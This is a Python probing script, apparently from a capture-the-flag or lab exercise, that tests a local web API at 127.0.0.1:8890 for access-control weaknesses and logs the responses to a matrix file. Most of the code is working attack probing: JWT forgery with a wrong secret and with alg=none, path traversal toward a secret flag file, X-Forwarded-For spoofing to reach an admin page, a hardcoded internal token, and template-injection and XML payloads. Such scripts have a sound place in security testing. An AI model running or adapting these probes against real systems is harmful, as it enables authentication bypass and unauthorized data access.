# -*- coding: utf-8 -*-
"""API 端点全量清单 + 匿名鉴权矩阵（只读探测，不改档、不换 epoch）"""
import json, urllib.request, urllib.error, base64, hmac, hashlib, time

BASE = "http://127.0.0.1:8890"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def forge(sub="mallory", role="admin", tenant="t9", exp_delta=3600, alg="HS256", key=b"wrong-secret"):
    h = {"alg": alg, "typ": "JWT"}
    p = {"sub": sub, "role": role, "tenant": tenant, "exp": int(time.time()) + exp_delta}
    hh = b64u(json.dumps(h, separators=(",", ":")).encode())
    pp = b64u(json.dumps(p, separators=(",", ":")).encode())
    sig = "" if alg.lower() == "none" else b64u(hmac.new(key, f"{hh}.{pp}".encode(), hashlib.sha256).digest())
    return f"{hh}.{pp}.{sig}"

def req(method, path, body=None, headers=None):
    data = None
    hdrs = {"User-Agent": "recon/1.0"}
    if body is not None:
        data = json.dumps(body).encode()
        hdrs["Content-Type"] = "application/json"
    if headers:
        hdrs.update(headers)
    r = urllib.request.Request(BASE + path, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read(2048).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(1024).decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)

rows = []
def t(tag, method, path, body=None, headers=None):
    code, txt = req(method, path, body, headers)
    one = " ".join(txt.split())[:180]
    rows.append((tag, method, path, code, one))
    print(f"[{code}] {method:5s} {path:34s} {tag:22s} {one}")

# ---- 匿名 GET ----
for p in ["/", "/health", "/__ledger", "/api/openapi.json", "/admin",
          "/api/internal/debug", "/api/orders/1", "/api/user/profile",
          "/media/logo.txt", "/media/../secret/flag.txt",
          "/api/fetch", "/api/login", "/api/coupon/redeem",
          "/api/render/run", "/api/import", "/api/render/template", "/nope"]:
    t("anon", "GET", p)

# ---- 匿名 POST ----
t("anon", "POST", "/api/login", {"username": "alice", "password": "wrong"})
t("anon", "POST", "/api/coupon/redeem", {"code": "WELCOME50"})
t("anon", "POST", "/api/render/run", {"filename": "media\\logo.txt"})
t("anon", "POST", "/api/import", {"xml": "<r><a>1</a></r>"})
t("anon", "POST", "/api/render/template", {"template": "{{1+1}}"})

# ---- 伪造 JWT（HS256 错误密钥 + 未来 exp） ----
F = forge()
t("jwt_forged", "GET", "/api/user/profile", headers={"Authorization": "Bearer " + F})
t("jwt_forged", "GET", "/api/orders/1", headers={"Authorization": "Bearer " + F})
t("jwt_forged", "POST", "/api/coupon/redeem", {"code": "WELCOME50"}, {"Authorization": "Bearer " + F})
t("jwt_forged", "GET", "/api/fetch", headers={"Authorization": "Bearer " + F})

# ---- alg=none ----
N = forge(alg="none")
t("jwt_none", "GET", "/api/user/profile", headers={"Authorization": "Bearer " + N})

# ---- XFF 伪内部 ----
t("xff_exact_only", "GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1"})
t("xff_plus_host", "GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "127.0.0.1:8890"})
t("xff_localhost", "GET", "/admin", headers={"X-Forwarded-For": "localhost"})

# ---- 内部令牌 ----
t("internal_token", "GET", "/api/internal/debug", headers={"X-Internal-Token": "internal-service-token-7f2a"})

with open("_i7242_matrix.txt", "w", encoding="utf-8") as f:
    for r in rows:
        f.write("[%s] %-5s %-34s %-22s %s\n" % r)
print("saved _i7242_matrix.txt")
